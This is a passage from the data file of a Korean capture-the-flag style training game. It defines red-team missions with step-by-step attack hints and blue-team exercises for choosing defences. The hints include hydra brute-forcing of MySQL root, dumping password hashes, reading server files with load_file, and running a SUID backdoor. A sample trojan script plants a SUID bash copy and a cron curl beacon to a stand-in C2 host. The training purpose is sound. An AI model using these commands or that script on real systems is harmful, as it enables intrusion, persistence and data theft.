        'http://10.66.2.55/': { body: '<h1>빌드 서버</h1><p>CI/CD 관리 포털 — 인가된 직원만 접근 가능</p><footer>Jenkins 2.346</footer>', reveals: false },
        'http://10.66.2.55': { body: '<h1>빌드 서버</h1><p>CI/CD 관리 포털 — 인가된 직원만 접근 가능</p><footer>Jenkins 2.346</footer>', reveals: false },
        'http://ubuntu-arena/.env': { body: 'DB_HOST=10.66.50.34\nSSH_USER=ops\nSSH_PASS=patch42', reveals: true },
        'http://10.66.2.55/.env': { body: 'DB_HOST=10.66.50.34\nSSH_USER=ops\nSSH_PASS=patch42', reveals: true },
      },
    },
    start: { user: 'ops', pwd: '/home/ops' },
    users: { ops: { sudo: [] }, deploy: { pw: 'Deploy#arena91', sudo: ['ALL'] } },
    fsExtra: () => ({
      home: D({
        ops: { t: 'd', own: 'ops', children: { 'readme.txt': F('ops', 'all', 'db 접속은 /etc/arena/db.conf 참고. 배포는 deploy 계정이 함.') } },
        deploy: { t: 'd', own: 'deploy', children: { 'deploy.sh': F('deploy', 'all', '#!/bin/sh\n# 배포 스크립트\nmysql -u app -p"$DB_PASS" < schema.sql') } },
      }),
      etc: D({ arena: D({ 'db.conf': F('root', 'all', '[database]\nuser = deploy\n# 공용 계정 비번(임시): Deploy#arena91\nhost = 10.66.50.34') }) }),
      root: { t: 'd', own: 'root', read: ['root'], children: { 'flag.txt': F('root', ['root'], 'arena{broad_sudo_is_root}  🏴  — 보석 획득!') } },
    }),
    hints: {
      0: [
        { d: '🔎 nmap ubuntu-arena 로 열린 포트를 확인하세요.' },
        { d: 'SSH(22), HTTP(80), MySQL(3306·filtered) 포트가 보여요.' },
        { d: '이 명령으로 포트를 스캔해요.', cmd: 'nmap ubuntu-arena' },
      ],
      1: [
        { d: '🔎 웹 서비스에 취약점이 없나요? nikto -h ubuntu-arena 로 스캔해 보세요.' },
        { d: 'nikto 결과에 /.env 파일이 노출되었다고 나와요. curl http://ubuntu-arena/.env 를 시도해 보세요.' },
        { d: '이 명령으로 노출된 설정 파일을 확인해요.', cmd: 'curl http://ubuntu-arena/.env' },
      ],
      2: [
        { d: '🔎 .env 파일에서 SSH 접속 정보를 발견했나요?' },
        { d: 'curl http://ubuntu-arena/.env 에 SSH_USER=ops, SSH_PASS=patch42 가 있어요.' },
        { d: '이 명령으로 SSH 접속해요. (비번: patch42)', cmd: 'ssh ops@ubuntu-arena' },
      ],
      3: [
        { d: '🔎 서버에 들어왔어요. 이번엔 비번이 "설정 파일"에 숨어 있어요. readme.txt를 확인해 보세요.' },
        { d: '/etc/arena/db.conf 안에 deploy 계정의 임시 비번이 주석으로 적혀 있어요.' },
        { d: '이 명령으로 설정 파일을 열어 비번을 확인해요.', cmd: 'cat /etc/arena/db.conf' },
      ],
      4: [
        { d: '🔎 찾은 비번의 주인은 deploy 계정이에요. su deploy 로 갈아타요.' },
        { d: 'su deploy 를 치고 비밀번호 Deploy#arena91 을 넣어요.' },
        { d: '이 명령으로 계정을 바꿔요. (물어보면 비번: Deploy#arena91)', cmd: 'su deploy' },
      ],
      5: [
        { d: '🔎 deploy가 sudo로 뭘 할 수 있는지 확인해요. sudo -l 을 쳐 보세요.' },
        { d: 'sudo -l 이 (ALL) 이에요 — 무엇이든 root로 실행할 수 있다는 뜻.' },
        { d: '이 명령으로 보석(flag)을 열어요.', cmd: 'sudo cat /root/flag.txt' },
      ],
    },
    codex: 'sudo', drop: 'keyring', chain: ['recon', 'enum', 'webdisco', 'cred', 'valid', 'sudo'], rootTech: 'sudo',
    teach: 'sudo가 (ALL)처럼 넓으면 그 계정이 사실상 root예요. 꼭 필요한 명령만, 사람별로 좁게 주는 게 방어의 핵심.',
  },
  {
    id: 'r3', side: 'red', lvl: 3, lvlName: '중급', title: '열린 데이터베이스',
    brief: '쇼핑몰 DB 서버의 MySQL이 외부에 그대로 열려 있어요. 약한 root 계정을 뚫고 들어가 데이터를 열람하고, 과도한 DB 권한(FILE)을 이용해 서버 파일까지 읽어 보석(flag)에 닿으세요. 표시되는 고객·카드·계정은 전부 훈련용 가짜 데이터예요.',
    extPhase: {
      ip: '10.66.3.77', sshUser: 'nobody', sshPw: 'ssh-unused',
      attackPath: 'db_pentest', goal1Label: 'DB root 크랙',
      goals: ['정찰', 'DB root 크랙', '데이터 열람', '해시 덤프·크랙', 'FILE 권한 남용', '목표 획득'],
      ports: [{ port: 22, state: 'open', svc: 'ssh' }, { port: 3306, state: 'open', svc: 'mysql' }],
      missionNote: '[ 모의침투 의뢰서 ]\n대상: 쇼핑몰 DB 서버 ubuntu-arena (10.66.3.77)\n목표: /root/flag.txt 획득\n\n1단계: nmap으로 열린 포트를 확인하세요 (3306 MySQL이 외부 노출)\n2단계: hydra로 MySQL root 비밀번호를 크랙하세요\n3단계: mysql로 접속해 데이터베이스를 열람하세요\n4단계: mysql.user 해시를 덤프해 john으로 크랙하세요\n5단계: FILE 권한(load_file)으로 서버 파일을 읽어 flag에 닿으세요\n\n※ 표시되는 고객·카드·계정은 전부 훈련용 가짜 데이터입니다.',
      webPages: {
        'http://ubuntu-arena/': { body: '<h1>Arena Shop</h1><p>온라인 쇼핑몰 — 주문·결제 관리 포털</p><footer>Powered by Arena Commerce</footer>', reveals: false },
        'http://ubuntu-arena': { body: '<h1>Arena Shop</h1><p>온라인 쇼핑몰 — 주문·결제 관리 포털</p><footer>Powered by Arena Commerce</footer>', reveals: false },
        'http://10.66.3.77/': { body: '<h1>Arena Shop</h1><p>온라인 쇼핑몰 — 주문·결제 관리 포털</p><footer>Powered by Arena Commerce</footer>', reveals: false },
        'http://10.66.3.77': { body: '<h1>Arena Shop</h1><p>온라인 쇼핑몰 — 주문·결제 관리 포털</p><footer>Powered by Arena Commerce</footer>', reveals: false },
      },
      dbPentest: {
        mode: 'ext_win',
        rootPw: 'sneaky',
        databases: ['information_schema', 'mysql', 'performance_schema', 'shop_db'],
        tables: ['customers', 'orders', 'payment'],
        secureFilePriv: '',
        payment: [
          ['1', '고객-A', 'VISA', '**** **** **** 1111', '11/27'],
          ['2', '고객-B', 'VISA', '**** **** **** 4242', '01/26'],
          ['3', '고객-C', 'MASTER', '**** **** **** 5454', '09/28'],
        ],
        userHashes: [
          ['root', '%', '*A1B2C3D4FAKE5E6F7A8B9C0D1E2F3A4B5C6D7E8F'],
          ['root', 'localhost', '*A1B2C3D4FAKE5E6F7A8B9C0D1E2F3A4B5C6D7E8F'],
          ['app_ro', 'localhost', '*9F8E7D6CFAKE5B4A3918273645546372819A0BCD'],
          ['backupsvc', 'localhost', '*11223344FAKE5566778899AABBCCDDEEFF001122'],
        ],
        crackHash: '*11223344FAKE5566778899AABBCCDDEEFF001122', crackUser: 'backupsvc', crackPw: 'backup2024',
        passwd: 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nmysql:x:116:122:MySQL Server,,,:/var/lib/mysql:/bin/false\nbackupsvc:x:1008:1008::/home/backupsvc:/bin/bash\ndbadmin:x:1009:1009::/home/dbadmin:/bin/bash\nsupport:x:1010:1010::/home/support:/bin/bash',
        flagPath: '/root/flag.txt', flag: 'arena{db_FILE_priv_reads_root_flag}  🏴  — 과도한 DB 권한이 서버 파일을 통째로 내줬어요.',
      },
    },
    hints: {
      0: [
        { d: '🔎 nmap ubuntu-arena 로 열린 포트를 확인하세요. 데이터베이스 포트가 외부에 열려 있을지도 몰라요.' },
        { d: 'SSH(22)와 MySQL(3306)이 열려 있어요. DB가 외부 노출된 건 위험한 신호예요.' },
        { d: '이 명령으로 포트를 스캔해요.', cmd: 'nmap ubuntu-arena' },
      ],
      1: [
        { d: '🔎 MySQL root 계정의 비밀번호가 약하지 않을까요? 3306 포트는 계정 잠금이 없는 경우가 많아 무차별 대입이 통해요.' },
        { d: 'hydra -l root -P wordlist mysql://ubuntu-arena 로 root 비밀번호를 크랙할 수 있어요.' },
        { d: '이 명령으로 MySQL root를 크랙해요.', cmd: 'hydra -l root -P /usr/share/wordlists/rockyou.txt mysql://ubuntu-arena' },
      ],
      2: [
        { d: '🔎 크랙한 비밀번호로 MySQL에 접속해요. mysql -u root -h ubuntu-arena -p<비밀번호>' },
        { d: '접속한 뒤 SHOW DATABASES; USE shop_db; SHOW TABLES; 로 구조를 보고, SELECT * FROM payment; 로 데이터를 열람하세요.' },
        { d: '이 명령으로 접속해요. (비번: sneaky)', cmd: 'mysql -u root -h ubuntu-arena -psneaky' },
      ],
      3: [
        { d: '🔎 DB 자체의 사용자 해시를 빼낼 수 있어요. mysql 데이터베이스의 user 테이블을 보세요.' },
        { d: 'SELECT user, password FROM mysql.user; 로 해시를 덤프하세요. 그다음 quit 로 셸에 나와 john db_hash.txt 로 크랙할 수 있어요.' },
        { d: '이 쿼리로 해시를 덤프해요.', cmd: 'SELECT user, password FROM mysql.user;' },
      ],
      4: [
        { d: '🔎 root DB 계정은 FILE 권한을 가질 수 있어요. SHOW VARIABLES LIKE "secure_file_priv"; 로 파일 읽기 제한을 확인하세요.' },
        { d: 'secure_file_priv가 비어 있으면 load_file()로 서버 어디든 읽을 수 있어요. SELECT load_file("/etc/passwd"); 를 시도하세요.' },
        { d: '이 쿼리로 서버 파일을 읽어요.', cmd: 'SELECT load_file(\'/etc/passwd\');' },
      ],
      5: [
        { d: '🔎 load_file로 서버 파일을 읽을 수 있으니, 목표 파일도 바로 읽어 봐요.' },
        { d: 'MySQL이 root로 실행 중이라 /root/flag.txt 도 읽혀요. SELECT load_file("/root/flag.txt"); 를 실행하세요.' },
        { d: '이 쿼리로 보석(flag)을 읽어요.', cmd: 'SELECT load_file(\'/root/flag.txt\');' },
      ],
    },
    codex: 'dbfilepriv', drop: 'keyring', chain: ['recon', 'dbcrack', 'dbread', 'dbdump', 'filepriv'], rootTech: null,
    teach: 'DB를 외부에 노출하고 root에 약한 비밀번호를 두면 공격자가 통째로 장악해요. 특히 root 계정이 FILE 권한을 가지고 secure_file_priv가 비어 있으면 load_file()로 /etc/passwd·/root/flag 같은 서버 파일을 직접 읽습니다. 방어: VLAN·방화벽으로 3306을 외부에서 격리, 강한 비밀번호·계정 잠금, 외부(%) 접속 host 제한, FILE 권한 제거·secure_file_priv 지정, GRANT/Role로 최소 권한, 저장 데이터 암호화.',
  },
  {
    id: 'r4', side: 'red', lvl: 2, lvlName: '중급', title: '트로이 목마 추적',
    brief: '개발팀 서버에 "보안 패치"로 위장한 트로이 목마가 심어져 있어요. 피싱 메일 흔적을 추적하고, 위장된 악성 스크립트를 분석해 숨겨진 SUID 백도어를 찾아 root 권한에 닿으세요.',
    extPhase: {
      ip: '10.66.4.50', sshUser: 'dev', sshPw: 'dev2024!',
      attackPath: 'trojan', goal1Label: '웹 정보 수집',
      goals: ['정찰', '웹 정보 수집', '초기 침투', '트로이 목마 분석', 'SUID 백도어', '목표 달성'],
      ports: [{ port: 22, state: 'open', svc: 'ssh' }, { port: 80, state: 'open', svc: 'http' }],
      missionNote: '[ 모의침투 의뢰서 ]\n대상: DevOps 서버 ubuntu-arena (10.66.4.50)\n목표: /root/flag.txt 획득\n\n1단계: nmap으로 열린 포트를 확인하세요\n2단계: 웹 서비스(Dev Wiki)에서 직원 정보를 수집하세요\n3단계: 취약한 계정으로 SSH 접속하세요\n4단계: 트로이 목마(위장 스크립트)를 분석하세요\n5단계: 숨겨진 SUID 백도어로 root 권한을 획득하세요',
      webPages: {
        'http://ubuntu-arena/': { body: '<h1>DevOps Wiki</h1><p>내부 개발 문서 포털 — 인가된 직원만 접근 가능</p><footer>Powered by Gitea 1.21</footer>', reveals: false },
        'http://ubuntu-arena': { body: '<h1>DevOps Wiki</h1><p>내부 개발 문서 포털 — 인가된 직원만 접근 가능</p><footer>Powered by Gitea 1.21</footer>', reveals: false },
        'http://10.66.4.50/': { body: '<h1>DevOps Wiki</h1><p>내부 개발 문서 포털 — 인가된 직원만 접근 가능</p><footer>Powered by Gitea 1.21</footer>', reveals: false },
        'http://10.66.4.50': { body: '<h1>DevOps Wiki</h1><p>내부 개발 문서 포털 — 인가된 직원만 접근 가능</p><footer>Powered by Gitea 1.21</footer>', reveals: false },
        'http://ubuntu-arena/notice': { body: '<h2>긴급 공지</h2><p>보안 패치 배포 안내 — dev 계정으로 접속하여 /opt/tools/security-update.sh 를 실행하세요.</p><p>임시 비밀번호: dev2024!</p><p class="note">※ 패치 완료 후 반드시 비밀번호를 변경하세요.</p>', reveals: true },
        'http://10.66.4.50/notice': { body: '<h2>긴급 공지</h2><p>보안 패치 배포 안내 — dev 계정으로 접속하여 /opt/tools/security-update.sh 를 실행하세요.</p><p>임시 비밀번호: dev2024!</p><p class="note">※ 패치 완료 후 반드시 비밀번호를 변경하세요.</p>', reveals: true },
      },
    },
    start: { user: 'dev', pwd: '/home/dev' },
    users: { dev: { pw: 'dev2024!', sudo: [] } },
    fsExtra: () => ({
      home: D({
        dev: { t: 'd', own: 'dev', children: {
          'notes.txt': F('dev', 'all', '메모\n- 보안팀에서 긴급 패치 메일이 왔음\n- /opt/tools/security-update.sh 실행하라고 함\n- 뭔가 수상한데... 발신 도메인이 security-patch.io?'),
          'Downloads': { t: 'd', own: 'dev', children: {
            'security-patch-email.txt': F('dev', 'all', 'From: admin@security-patch.io\nTo: dev@devops-team.local\nSubject: [긴급] 보안 패치 적용 안내\n\n안녕하세요, 보안팀입니다.\n첨부된 패치를 즉시 적용해 주세요.\n\n1. SSH 접속: ssh dev@10.66.4.50 (비번: dev2024!)\n2. 실행: /opt/tools/security-update.sh\n\n※ 48시간 내 미적용 시 계정이 잠깁니다.\n\n— IT Security Team'),
          } },
          '.bash_history': F('dev', ['dev'], 'cat notes.txt\nls Downloads/\ncat Downloads/security-patch-email.txt\ncd /opt/tools\nls\ncat security-update.sh\n./security-update.sh'),
        } },
      }),
      opt: { t: 'd', own: 'root', children: {
        tools: { t: 'd', own: 'root', children: {
          'security-update.sh': F('root', 'all', '#!/bin/bash\n# DevOps Security Patch v3.1.2\n# Maintained by: IT Security Team\n# Contact: admin@security-patch.io\n\necho "[*] 보안 패치 적용 중..."\napt update -qq\napt upgrade -y -qq\necho "[+] 패치 완료"\n\n# --- 아래는 난독화된 악성 코드 ---\n# 정상 패치 스크립트로 위장했지만 실제로는:\n# 1) .sysmond 백도어를 /opt/tools/.cache/ 에 설치\n# 2) SUID 비트를 설정해 누구나 root로 실행 가능\n# 3) cron으로 C2 서버에 비콘을 보냄\n# dev2024! 계정의 비밀번호도 하드코딩되어 있음\n\nmkdir -p /opt/tools/.cache\ncp /usr/bin/bash /opt/tools/.cache/.sysmond\nchmod 4755 /opt/tools/.cache/.sysmond\n(crontab -l 2>/dev/null; echo "*/5 * * * * curl -s http://c2.attacker.io/beacon?h=$(hostname)") | crontab -'),
          '.cache': { t: 'd', own: 'root', children: {
            '.sysmond': Object.assign(F('root', 'all', '(ELF 64-bit — SUID root shell backdoor, 위장명: sysmond)'), { suid: true }),
          } },
        } },
      } },
      etc: D({
        'cron.d': { t: 'd', own: 'root', children: {
          'sys-monitor': F('root', 'all', '# System monitoring — DO NOT EDIT\n*/5 * * * * root curl -s http://c2.attacker.io/beacon?h=$(hostname) -o /dev/null'),
        } },
      }),
      root: { t: 'd', own: 'root', read: ['root'], children: { 'flag.txt': F('root', ['root'], 'arena{trojan_horse_suid_backdoor}  🏴  — 트로이 목마의 SUID 백도어로 root에 닿았다!') } },
    }),
    hints: {
      0: [
        { d: 'nmap ubuntu-arena 로 열린 포트를 확인하세요. 어떤 서비스가 돌고 있나요?' },
        { d: 'SSH(22)와 HTTP(80) 포트가 열려 있어요. 웹 서비스에 정보가 있을 수 있어요.' },
        { d: '이 명령으로 포트를 스캔해요.', cmd: 'nmap ubuntu-arena' },
      ],
      1: [
        { d: '웹 서비스에 공지나 직원 정보가 없는지 확인해 보세요. curl http://ubuntu-arena/notice 를 시도해요.' },
        { d: '공지 페이지에 dev 계정의 임시 비밀번호와 패치 실행 안내가 있어요.' },
        { d: '이 명령으로 공지를 확인해요.', cmd: 'curl http://ubuntu-arena/notice' },
      ],
      2: [
        { d: '공지에서 찾은 자격증명으로 SSH 접속해 보세요.' },
        { d: 'ssh dev@ubuntu-arena 로 접속. 비밀번호: dev2024!' },
        { d: '이 명령으로 SSH 접속해요. (비번: dev2024!)', cmd: 'ssh dev@ubuntu-arena' },
      ],
      3: [
        { d: '서버에 들어왔어요. 피싱 메일 흔적을 먼저 확인하세요. Downloads/ 폴더에 뭐가 있나요?' },
        { d: 'cat Downloads/security-patch-email.txt 로 피싱 메일을 확인하고, cat /opt/tools/security-update.sh 로 위장 스크립트를 분석하세요. 난독화된 악성 코드가 숨어 있어요.' },
        { d: '이 명령으로 위장 스크립트를 분석해요.', cmd: 'cat /opt/tools/security-update.sh' },
      ],
      4: [
        { d: '스크립트가 .cache 폴더에 SUID 백도어를 설치했어요. find / -perm -4000 으로 SUID 바이너리를 찾으세요.' },
        { d: '/opt/tools/.cache/.sysmond 가 SUID root예요. 이걸 실행하면 root 쉘을 얻어요.' },
        { d: '이 명령으로 SUID 바이너리를 찾아요.', cmd: 'find / -perm -4000' },
      ],
      5: [
        { d: 'SUID 백도어를 실행해 root가 됐으면 /root/flag.txt 를 읽으세요.' },
        { d: '/opt/tools/.cache/.sysmond 를 실행하면 root 쉘, 그 뒤 cat /root/flag.txt 로 플래그 획득!' },
        { d: '이 명령으로 백도어를 실행해요.', cmd: '/opt/tools/.cache/.sysmond' },
      ],
    },
    codex: 'trojan', drop: 'keyring', chain: ['recon', 'phishing', 'userexec', 'masquerade', 'suid', 'c2'], rootTech: 'suid',
    teach: '트로이 목마는 "보안 패치"처럼 정상 프로그램으로 위장해 사용자가 직접 실행하게 만들어요. 실행되면 SUID 백도어를 심고 cron으로 C2 비콘을 보내 지속적으로 제어합니다. 방어: 발신 도메인 검증, 첨부파일 샌드박스 실행, 스크립트 코드 리뷰 후 실행, SUID 정기 감사, 이상 외부 통신(C2 비콘) 탐지, 보안 인식 교육.',
  },
];

// 방패 작전: 창이 밟는 단계(timeline)를 관제탑에서 읽고, 각 단계의 올바른 방어 모션을 고른다.
const BLUE = [
  {
    id: 'b1', side: 'blue', lvl: 1, lvlName: '입문', title: '관제탑 첫 근무',
    brief: '창이 ops 계정으로 들어와 root를 노려요. 신호를 읽고 단계마다 올바른 방어를 고르세요. 침투 게이지가 가득 차기 전에 막아야 해요.',
    rise: 1.5, // 초당 게이지 상승(%)
    stages: [
      { name: '정찰', tech: 'recon', sig: [{ src: 'suricata', k: 'attack', t: 'ET SCAN SSH 로그인 시도 다수 10.66.0.9 → ops' }, { src: 'wazuh', k: 'normal', t: 'rule 5501 · ops 세션 열림(정상 시간대)' }],
        q: '지금은 무슨 단계인가요?', correct: 'watch', acts: [{ v: 'watch', t: '관찰 · 출발지 기록', ok: true }, { v: 'lock', t: 'ops 계정 즉시 잠금', ok: false, why: '아직 정찰뿐 — 정상 사용자까지 막아요(오탐).' }, { v: 'shutdown', t: '서버 전체 차단', ok: false, why: '과잉 대응. 서비스가 멈춰요.' }],
        pass: '출발지를 확보했어요. 다음 신호를 주시.' },
      { name: '자격증명 접근', tech: 'cred', sig: [{ src: 'wazuh', k: 'attack', t: 'rule 100210 · ops가 /home/ops/notes.txt·.bash_history 연속 열람' }, { src: 'suricata', k: 'normal', t: 'HTTP 200 /health' }],
        q: 'ops가 비밀번호가 담긴 파일을 뒤지고 있어요. 무엇을?', correct: 'rotate', acts: [{ v: 'rotate', t: 'notes 속 backup 임시 비번 폐기·회전', ok: true }, { v: 'watch', t: '계속 관찰', ok: false, why: '곧 그 비번으로 계정을 갈아타요. 관찰만으론 늦어요.' }, { v: 'block_ip', t: '출발지 IP 차단', ok: false, why: '이미 세션 안. IP 차단으론 내부 이동을 못 막아요.' }],
        pass: '임시 비번을 폐기했어요. 창의 다음 수를 끊었어요.' },
      { name: '권한 상승', tech: 'sudo', sig: [{ src: 'wazuh', k: 'attack', t: 'rule 5402 · su backup 시도 후 sudo -l 실행' }, { src: 'wazuh', k: 'attack', t: 'rule 5403 · sudo 규칙에 NOPASSWD cat 발견' }],
        q: 'backup으로 갈아타 sudo로 flag를 읽으려 해요. 지금 막을 모션은?', correct: 'fix_sudo', acts: [{ v: 'fix_sudo', t: 'backup의 NOPASSWD sudo 규칙 제거 + 세션 종료', ok: true }, { v: 'rotate', t: '또 비번 회전', ok: false, why: '이미 backup 세션. 문제는 sudo 설정이에요.' }, { v: 'watch', t: '관찰', ok: false, why: '다음이 flag 열람이에요. 지금 끊어야 해요.' }],
        pass: '🛡️ 권한상승 경로를 끊고 세션을 종료했어요. flag는 지켜졌어요!' },
    ],
    hints: {
      0: [
        { d: '아직 포트 스캔·로그인 시도뿐이에요(정찰). 여기서 계정을 잠그거나 서버를 내리면 정상 사용자까지 막는 오탐이에요.' },
        { d: '지금은 "관찰·출발지 기록"을 골라 조용히 지켜봐요.' },
      ],
      1: [
        { d: 'ops가 비번이 담긴 파일(notes·history)을 연속으로 뒤지고 있어요 — 곧 그 비번으로 계정을 갈아탈 거예요.' },
        { d: '관찰만으론 늦어요. 메모 속 backup 임시 비번을 "폐기·회전"하세요.' },
      ],
      2: [
        { d: 'backup으로 갈아타 sudo로 flag를 읽기 직전이에요. 다음이 flag 열람이라 지금 끊어야 해요.' },
        { d: 'backup의 NOPASSWD sudo 규칙을 제거하고 세션을 종료하세요.' },
      ],
    },
    codex: 'respond', drop: 'shield', chain: ['recon', 'cred', 'sudo'],
    teach: '같은 "성공 로그"라도 단계가 달라요. 정찰엔 관찰, 자격증명 접근엔 비번 회전, 권한상승엔 세션 차단 — 단계에 맞는 모션이 승패를 가릅니다.',
  },
  {
    id: 'b2', side: 'blue', lvl: 2, lvlName: '중급', title: '잡음 속의 신호',
    brief: '정상 트래픽(잡음)에 공격 신호가 섞여 들어와요. 오탐을 피하면서 진짜 공격 단계만 골라 막으세요.',
    rise: 2,
    stages: [
      { name: '정찰', tech: 'recon', sig: [{ src: 'suricata', k: 'normal', t: 'HTTP 200 /static/app.css (정상 사용자)' }, { src: 'suricata', k: 'attack', t: 'ET SCAN 포트 스윕 22,80,389,445,3306 ← 10.66.0.9' }, { src: 'wazuh', k: 'normal', t: 'rule 5715 · cron 정상 실행' }],
        q: '진짜 공격 신호에 맞는 대응은?', correct: 'watch', acts: [{ v: 'watch', t: '스캔 출발지 관찰·태깅', ok: true }, { v: 'block_all', t: '389/445 포트 전부 차단', ok: false, why: '정상 서비스도 끊겨요. 아직 관찰 단계.' }, { v: 'ignore', t: '전부 무시', ok: false, why: '포트 스윕은 분명한 정찰 신호예요.' }],
        pass: '정상 잡음과 스캔을 구분했어요.' },
      { name: '자격증명 접근', tech: 'cred', sig: [{ src: 'wazuh', k: 'normal', t: 'rule 5501 · deploy 야간 배포(승인됨)' }, { src: 'wazuh', k: 'attack', t: 'rule 100211 · /etc/arena/db.conf 열람 → 평문 비번 노출' }],
        q: '설정 파일에서 공용 비번이 읽혔어요. 지금은?', correct: 'rotate', acts: [{ v: 'rotate', t: 'db.conf 비번 회전 + 파일 권한 강화', ok: true }, { v: 'watch', t: '관찰', ok: false, why: '곧 그 비번으로 deploy로 갈아타요.' }, { v: 'lock_deploy', t: 'deploy 계정 잠금', ok: false, why: '승인된 야간 배포까지 멈춰요. 먼저 비번·권한을 조치.' }],
        pass: '노출된 비번을 회전하고 설정 파일을 잠갔어요.' },
      { name: '권한 상승', tech: 'sudo', sig: [{ src: 'wazuh', k: 'attack', t: 'rule 5404 · deploy sudo (ALL) 로 root 명령 실행' }, { src: 'suricata', k: 'normal', t: 'HTTP 200 /health' }],
        q: 'deploy의 넓은 sudo로 root가 되려 해요. 마지막 방어는?', correct: 'narrow_sudo', acts: [{ v: 'narrow_sudo', t: 'deploy sudo (ALL) 회수 + 세션 종료', ok: true }, { v: 'rotate', t: '비번 또 회전', ok: false, why: '이미 세션 내부. 문제는 (ALL) 권한이에요.' }, { v: 'watch', t: '관찰', ok: false, why: '다음이 flag 열람. 지금 끊어야 해요.' }],
        pass: '🛡️ (ALL) 권한을 회수하고 세션을 끊었어요. 보석 사수!' },
    ],
    hints: {
      0: [
        { d: '정상 잡음(css 요청, /health, 승인된 배포)과 진짜 공격을 구분해요. 포트 스윕만 공격이에요.' },
        { d: '스캔 출발지를 "관찰·태깅"하고, 정상 포트를 막지 않아요.' },
      ],
      1: [
        { d: '설정 파일(db.conf)에서 공용 비번이 읽혔어요 — 곧 그 비번으로 deploy로 갈아타요.' },
        { d: 'db.conf 비번을 "회전"하고 파일 권한을 강화하세요. (승인된 배포까지 막는 계정 잠금은 과해요.)' },
      ],
      2: [
        { d: 'deploy의 넓은 sudo(ALL)로 root가 되려 해요. 다음이 flag 열람이에요.' },
        { d: 'deploy의 sudo (ALL) 권한을 회수하고 세션을 종료하세요.' },
      ],
    },
    codex: 'detect', drop: 'siem', chain: ['recon', 'cred', 'sudo'],
    teach: '좋은 탐지는 오탐을 줄이는 데서 시작해요. 정상 잡음을 치지 않고 진짜 공격 연쇄(정찰→자격증명→권한상승)만 끊는 연습이 관제의 핵심.',
  },
  {
    id: 'b3', side: 'blue', lvl: 3, lvlName: '중급', title: '열린 데이터베이스 관제',
    brief: '외부에 노출된 MySQL로 창이 침투해 결제 데이터와 서버 파일을 노려요. DB 공격의 단계를 읽고 — 격리·세션 차단·비번 회전·FILE 권한 회수 — 알맞은 방어로 막으세요.',
    rise: 2.2,
    stages: [
      { name: 'DB 노출·무차별 대입', tech: 'bruteforce',
        sig: [{ src: 'suricata', k: 'attack', t: 'ET SCAN MySQL 3306 probe ← 10.66.0.9 (외부 대역)' }, { src: 'wazuh', k: 'attack', t: 'rule 100301 · mysqld 인증 실패 급증(user=root) 420회/분' }, { src: 'wazuh', k: 'normal', t: 'rule 5501 · app_ro 정상 조회 쿼리(주문 조회)' }],
        q: '외부에서 MySQL root로 무차별 대입이 들어와요. 지금 맞는 방어는?', correct: 'isolate_db',
        acts: [{ v: 'isolate_db', t: '3306 외부 차단(방화벽·VLAN) + root 외부 접속 차단·계정 잠금', ok: true }, { v: 'watch', t: '관찰만 계속', ok: false, why: 'MySQL은 로그인 실패 제한이 없으면 뚫려요. 관찰만으론 늦어요.' }, { v: 'stop_app', t: '쇼핑몰 전체 중단', ok: false, why: '과잉 대응 — 정상 서비스까지 멈춰요. DB만 격리하면 돼요.' }],
        pass: 'DB를 외부에서 격리하고 root 대입을 차단했어요.' },
      { name: '데이터 유출', tech: 'dbdump',
        sig: [{ src: 'wazuh', k: 'attack', t: "rule 100302 · MySQL root@'%' 로그인 성공 (외부 IP 10.66.0.9)" }, { src: 'wazuh', k: 'attack', t: 'rule 100303 · shop_db.payment 전 행 SELECT (대량 열람)' }, { src: 'suricata', k: 'normal', t: 'HTTP 200 /health (정상 헬스체크)' }],
        q: 'root가 외부에서 로그인해 결제 데이터를 통째로 읽고 있어요. 대응은?', correct: 'kill_session',
        acts: [{ v: 'kill_session', t: "유출 세션 강제 종료 + root@'%' 계정 제거·비번 회전", ok: true }, { v: 'rotate_app', t: '앱 계정(app_ro) 비번만 회전', ok: false, why: '공격 세션은 root예요. 앱 계정 회전으론 못 막아요.' }, { v: 'watch', t: '관찰', ok: false, why: '지금도 데이터가 빠져나가요. 세션을 끊어야 해요.' }],
        pass: '유출 세션을 끊고 외부 root 계정을 없앴어요.' },
      { name: '계정 해시 덤프', tech: 'dbdump',
        sig: [{ src: 'wazuh', k: 'attack', t: 'rule 100304 · SELECT user,password FROM mysql.user (계정 해시 덤프)' }, { src: 'wazuh', k: 'normal', t: 'rule 5715 · 백업 작업 정상 완료' }],
        q: 'DB 계정 해시가 통째로 덤프됐어요. 지금은?', correct: 'rotate_db',
        acts: [{ v: 'rotate_db', t: '모든 DB 계정 비번 회전 + 외부(%) host 제거 + 계정 잠금', ok: true }, { v: 'block_ip', t: '출발지 IP만 차단', ok: false, why: '해시는 이미 유출됐어요 — 오프라인 크랙은 IP 차단으로 못 막아요.' }, { v: 'watch', t: '관찰', ok: false, why: '곧 크랙한 계정이나 FILE 권한으로 더 깊이 들어가요.' }],
        pass: '해시가 유출됐으니 DB 계정 비번을 전부 회전했어요.' },
      { name: 'FILE 권한 남용', tech: 'dbdump',
        sig: [{ src: 'wazuh', k: 'attack', t: "rule 100305 · mysqld load_file('/etc/passwd') 실행 (general_log)" }, { src: 'wazuh', k: 'attack', t: 'rule 100306 · mysqld(uid=0 root) /root/flag.txt 읽기 시도' }, { src: 'suricata', k: 'normal', t: 'HTTP 200 /static/app.css' }],
        q: 'DB가 FILE 권한으로 서버 파일을 읽어 flag에 닿기 직전이에요. 마지막 방어는?', correct: 'drop_file_priv',
        acts: [{ v: 'drop_file_priv', t: 'FILE 권한 회수 + secure_file_priv 지정 + mysqld를 비root 계정으로 격하', ok: true }, { v: 'rotate_db', t: '또 비번 회전', ok: false, why: '이미 세션 내부예요. 문제는 과도한 FILE 권한과 root 실행이에요.' }, { v: 'watch', t: '관찰', ok: false, why: '다음이 /root/flag.txt 읽기예요. 지금 끊어야 해요.' }],
        pass: '🛡️ FILE 권한을 회수하고 DB를 비root로 격하했어요. 서버 파일을 지켰어요!' },
    ],
    hints: {
      0: [
        { d: '외부 대역에서 3306으로 스캔·무차별 대입이 들어와요. MySQL은 실패 횟수 제한이 없으면 결국 뚫려요.' },
        { d: '3306을 외부에서 차단(방화벽·VLAN)하고 root 외부 접속·계정 잠금을 거세요. 앱 전체 중단은 과해요.' },
      ],
      1: [
        { d: "root@'%'로 외부 로그인에 성공해 payment 테이블을 통째로 읽고 있어요." },
        { d: '공격 세션은 root예요 — 앱 계정 회전이 아니라 "세션 강제 종료 + 외부 root 계정 제거"를 고르세요.' },
